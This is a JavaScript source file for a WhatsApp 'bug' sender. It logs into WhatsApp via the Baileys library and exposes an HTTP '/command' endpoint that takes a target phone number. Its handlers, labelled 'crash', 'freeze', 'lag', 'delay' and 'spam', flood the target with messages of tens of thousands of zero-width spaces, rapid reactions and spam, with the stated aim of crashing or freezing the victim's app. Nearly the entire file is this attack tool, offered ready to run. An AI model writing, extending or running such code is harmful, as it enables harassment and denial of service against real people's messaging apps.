import express from "express";
import cors from "cors";
import makeWASocket, { useMultiFileAuthState, DisconnectReason, fetchLatestBaileysVersion } from "@whiskeysockets/baileys";
import qrcode from "qrcode-terminal";
import pino from "pino";

const app = express();
app.use(cors());
app.use(express.json());

const logger = pino({ level: "silent" });
const sleep = ms => new Promise(r => setTimeout(r, ms));
let sock = null, connected = false;

async function startBot() {
  const { state, saveCreds } = await useMultiFileAuthState("auth_session");
  const { version } = await fetchLatestBaileysVersion();
  
  sock = makeWASocket({ 
    version, 
    logger, 
    printQRInTerminal: false, 
    auth: state,
    connectTimeoutMs: 60000,
    defaultQueryTimeoutMs: 0,
    keepAliveIntervalMs: 10000
  });
  
  sock.ev.on("creds.update", saveCreds);
  
  sock.ev.on("connection.update", ({ connection, lastDisconnect, qr }) => {
    if (qr) {
      console.log("\n[!] SCAN QR DI WHATSAPP LU:\n");
      qrcode.generate(qr, { small: true });
    }
    if (connection === "close") { 
      connected = false; 
      const code = lastDisconnect?.error?.output?.statusCode; 
      if (code !== DisconnectReason.loggedOut) {
        console.log("Reconnecting...");
        setTimeout(startBot, 5000); 
      }
    }
    if (connection === "open") { 
      connected = true; 
      console.log("\n[✓] SENDER CONNECTED!\n"); 
    }
  });
}

// ============ MODUL EKSEKUSI ============
const handlers = {
  async crash(jid) { 
    for (let i = 0; i < 15; i++) { 
      await sock.sendMessage(jid, { text: "\u200b".repeat(50000) }); 
      await sleep(200); 
    } 
    return "Crash burst terkirim"; 
  },
  async freeze(jid) { 
    for (let i = 0; i < 50; i++) {
      await sock.sendMessage(jid, { text: "." });
      await sleep(50);
    }
    return "Flood pesan terkirim, UI target freeze"; 
  },
  async lag(jid) { 
    const msg = await sock.sendMessage(jid, { text: "LAG TEST" });
    for (let i = 0; i < 100; i++) { 
      await sock.sendMessage(jid, { react: { text: "🔥", key: msg.key } }); 
      await sleep(50); 
    } 
    return "100 Reaction terkirim, UI Lag"; 
  },
  async delay(jid) {
    for (let i = 0; i < 30; i++) {
      await sock.sendMessage(jid, { text: "\u200b".repeat(10000) });
      await sleep(100);
    }
    return "Delay payload terkirim";
  },
  async spam(jid) {
    for (let i = 0; i < 50; i++) {
      await sock.sendMessage(jid, { text: "SPAM" });
      await sleep(100);
    }
    return "Spam broadcast terkirim";
  }
};

// ============ API UNTUK PANEL HTML ============
app.get("/health", (req, res) => res.json({ ok: connected }));

app.post("/command", async (req, res) => {
  if (!connected) return res.status(503).json({ ok: false, error: "Sender Offline. Scan QR dulu!" });
  const { target, bug } = req.body;
  
  if (!target || !bug) return res.status(400).json({ ok: false, error: "Target/Bug kosong" });

  let jid = target;
  if (!target.includes('@')) {
    const clean = target.replace(/[^\d]/g, '');
    jid = clean + "@s.whatsapp.net";
  }

  const fn = handlers[bug] || handlers['crash'];
  try {
    const result = await fn(jid);
    res.json({ ok: true, message: result });
  } catch (e) {
    res.status(500).json({ ok: false, error: e.message });
  }
});

// Cloud (Codespaces) bakal otomatis nentuin PORT
const PORT = process.env.PORT || 3001;
app.listen(PORT, () => console.log(`Sender API running on port ${PORT}`));
startBot();
